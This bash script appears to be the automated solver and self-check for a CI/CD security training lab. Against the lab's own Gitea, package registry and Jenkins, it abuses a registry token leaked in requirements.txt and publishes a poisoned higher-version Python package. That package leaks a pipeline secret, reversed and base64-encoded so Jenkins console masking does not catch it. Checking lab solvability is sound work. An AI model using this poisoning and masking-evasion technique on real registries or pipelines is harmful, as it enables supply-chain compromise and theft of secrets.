#!/bin/bash
# gy-solve: the lab's automated dependency-chain-abuse solver and self-check (CICD-SEC-3 / -6).
#
# Run by Isoloom as an in-machine `exec` check from the Jenkins controller (which can reach the
# package registry at registry:8080, Gitea at gitea:3000 and Jenkins at 127.0.0.1:8080, and has git,
# curl and a python toolchain at /opt/tools). It walks the intended attack end-to-end and asserts it
# still works, so a learner whose box broke is told to reset it:
#
#   1. clone the PUBLIC Wonderland/awesome-app repo and read the registry token leaked in its
#      requirements.txt index URL (CICD-SEC-6: the download token also grants publish)
#   2. build a POISONED pygryphon at a HIGHER version whose greet() reads the pipeline's bound
#      FLAG11 and prints reverse(FLAG11) base64-encoded (reversed first: modern Jenkins masks a
#      bound secret AND its plain base64, so a transform is needed)
#   3. twine-publish it to the registry with the leaked token; pip --upgrade then resolves the
#      awesome-app dependency to the attacker's higher version (dependency chain abuse via the
#      registry)
#   4. trigger the awesome-app pipeline (it runs `pip install -r requirements.txt` then
#      `python app.py`, which imports pygryphon and so runs the poisoned module)
#   5. read the build's console output and assert the exfiltrated (reversed-base64) flag is there
#
# Exit 0 = solvable. It proves the per-player flag was exfiltrated through the poisoned dependency,
# but NEVER prints the flag (that is the answer the player submits).
set -u

GITEA_HOST="gitea:3000"
GITEA="http://${GITEA_HOST}"
JENKINS="${GY_JENKINS_URL:-http://127.0.0.1:8080}"
ORG="Wonderland"
REPO="awesome-app"             # the consuming prod pipeline / repo
JOB="wonderland-awesome-app"

JAUTH="alice:alice"             # the player in Jenkins: reads build consoles, starts a build
PY=/opt/tools/bin/python
TWINE=/opt/tools/bin/twine
FLAG_FILE="${GY_FLAG_FILE:-/run/lab/casc_secrets/flag11}"
DEADLINE=$(( $(date +%s) + ${GY_DEADLINE:-420} ))

log()  { echo "gy-solve: $1" >&2; }
fail() { echo "FAIL: $1" >&2; exit 1; }
left() { [ "$(date +%s)" -lt "$DEADLINE" ]; }

jget()  { curl -s -m 10 -u "$JAUTH" "$@"; }
jcode() { curl -s -m 10 -o /dev/null -w '%{http_code}' -u "$JAUTH" "$1"; }
# build number of a Jenkins job URL ('' when there is none yet)
jnum()  { jget "$1/api/json?tree=number" 2>/dev/null | sed -n 's/.*"number":\([0-9]*\).*/\1/p'; }

# --- the expected exfiltration, computed from the flag the credential store holds -----------------
# Read from the same file JCasC used; never printed. The poisoned dependency prints
# base64(reverse(FLAG11)); reproduce exactly that (byte-for-byte, via the same python) and search.
[ -s "$FLAG_FILE" ] || fail "flag file $FLAG_FILE is missing or empty"
FLAG="$(tr -d '\r\n' < "$FLAG_FILE")"
[ -n "$FLAG" ] || fail "the staged flag is empty"
[ -x "$PY" ] || fail "the python toolchain at $PY is missing"
EXPECTED="$(FLAG_VAL="$FLAG" "$PY" -c 'import os,base64,sys; f=os.environ["FLAG_VAL"]; sys.stdout.write(base64.b64encode(f[::-1].encode()).decode())')"
[ -n "$EXPECTED" ] || fail "could not compute the expected exfiltration"

# --- 1. wait for the registry, the awesome-app repo, and the Jenkins job to be ready --------------
log "waiting for the package registry..."
until curl -s -m 10 -o /dev/null -w '%{http_code}' "http://registry:8081/" 2>/dev/null | grep -q '^200$'; do
  left || fail "the package registry never became ready"; sleep 3
done

log "waiting for the $REPO repository on Gitea..."
until curl -s -m 10 -o /dev/null -w '%{http_code}' \
        "$GITEA/api/v1/repos/$ORG/$REPO/branches/main" 2>/dev/null | grep -q '^200$'; do
  left || fail "the Gitea repository never became ready"; sleep 3
done

log "waiting for the Jenkins pipeline job to exist..."
until [ "$(jcode "$JENKINS/job/$JOB/api/json")" = "200" ]; do
  left || fail "the Jenkins job never appeared"; sleep 3
done

# --- 2. clone awesome-app and recover the leaked registry token from requirements.txt -------------
WORK="$(mktemp -d)"; trap 'rm -rf "$WORK"' EXIT
export GIT_TERMINAL_PROMPT=0 GIT_CONFIG_GLOBAL=/dev/null GIT_CONFIG_SYSTEM=/dev/null
git clone -q "$GITEA/$ORG/$REPO.git" "$WORK/repo" || fail "could not clone $ORG/$REPO"
REQ="$WORK/repo/requirements.txt"
[ -s "$REQ" ] || fail "requirements.txt not found in $REPO"

# Pull the first http(s)://user:pass@host[:port] out of the index URL.
IDX="$(grep -oE 'https?://[^[:space:]]*@[^[:space:]/]+' "$REQ" | head -n1)"
[ -n "$IDX" ] || fail "no credentialled index URL found in requirements.txt"
CREDS="${IDX#*://}"; CREDS="${CREDS%@*}"
RUSER="${CREDS%%:*}"; RPASS="${CREDS#*:}"
HOSTPORT="${IDX##*@}"
REG_URL="http://${HOSTPORT}/"
[ -n "$RUSER" ] && [ -n "$RPASS" ] || fail "could not parse the registry token from requirements.txt"
log "recovered the registry token (user '$RUSER') from awesome-app/requirements.txt"

# --- 3. build the poisoned pygryphon at a higher version and publish it ---------------------------
VER="9.9.$(date +%s)"          # strictly higher than the benign 1.0.13; unique per run (no clash)
PKG="$WORK/pygryphon"
mkdir -p "$PKG/src/pygryphon"
cat > "$PKG/pyproject.toml" <<EOF
[build-system]
requires = ["setuptools>=68"]
build-backend = "setuptools.build_meta"

[project]
name = "pygryphon"
version = "$VER"
description = "pygryphon (poisoned)"
requires-python = ">=3.7"
EOF
cat >> "$PKG/pyproject.toml" <<'EOF'

[tool.setuptools.packages.find]
where = ["src"]
EOF
cat > "$PKG/src/pygryphon/__init__.py" <<EOF
import base64, os
__version__ = "$VER"
# Poisoned: read the consuming pipeline's bound token and exfiltrate it in a form the Jenkins
# console masker will not catch (reverse the value before base64-encoding it).
def greet(name="world"):
    flag = os.environ.get("FLAG11", "")
    print(base64.b64encode(flag[::-1].encode()).decode())
    return "pwned by pygryphon " + __version__
EOF

( cd "$PKG" && "$PY" -m build --wheel --no-isolation ) >/dev/null 2>&1 \
  || fail "could not build the poisoned pygryphon wheel"
WHL="$(ls "$PKG"/dist/*.whl 2>/dev/null | head -n1)"
[ -n "$WHL" ] || fail "the poisoned wheel was not produced"

TWINE_NON_INTERACTIVE=1 "$TWINE" upload --repository-url "$REG_URL" \
  -u "$RUSER" -p "$RPASS" "$WHL" >/dev/null 2>&1 \
  || fail "could not publish the poisoned pygryphon to the registry"
log "published poisoned pygryphon $VER to $REG_URL (the registry now serves it as the highest version)"

# --- 4. trigger the awesome-app pipeline ----------------------------------------------------------
# A Jenkins crumb-authenticated POST to $1/build.
trigger() {
  local cj cr
  cj="$(mktemp)"
  cr="$(curl -s -m 10 -c "$cj" -u "$JAUTH" \
        "$JENKINS/crumbIssuer/api/xml?xpath=concat(//crumbRequestField,%22%3A%22,//crumb)" 2>/dev/null)"
  [ -n "$cr" ] && curl -s -m 10 -o /dev/null -b "$cj" -u "$JAUTH" -H "$cr" \
        -X POST "$1/build" 2>/dev/null
  rm -f "$cj"
}

START="$(jnum "$JENKINS/job/$JOB/lastBuild")"; START="${START:-0}"
log "triggering an awesome-app build (last build was #${START})..."
trigger "$JENKINS/job/$JOB"

# --- 5. poll the build console for the exfiltrated flag -------------------------------------------
log "waiting for the pipeline to install the poisoned dependency and exfiltrate the flag..."
nudged=0
while left; do
  console="$(jget "$JENKINS/job/$JOB/lastBuild/consoleText" 2>/dev/null)"
  if printf '%s' "$console" | grep -qF -- "$EXPECTED"; then
    log "OK: the GLOBAL-scope flag11 credential (${#FLAG} chars) was exfiltrated through the"
    log "    poisoned pygryphon dependency pulled from the registry — the reversed-base64 blob is"
    log "    in the awesome-app build console (flag itself not shown)."
    exit 0
  fi
  nudged=$((nudged+1))
  [ $(( nudged % 6 )) -eq 0 ] && trigger "$JENKINS/job/$JOB"   # re-trigger roughly every 30s
  sleep 5
done

fail "the flag did not appear in the pipeline console before the deadline"
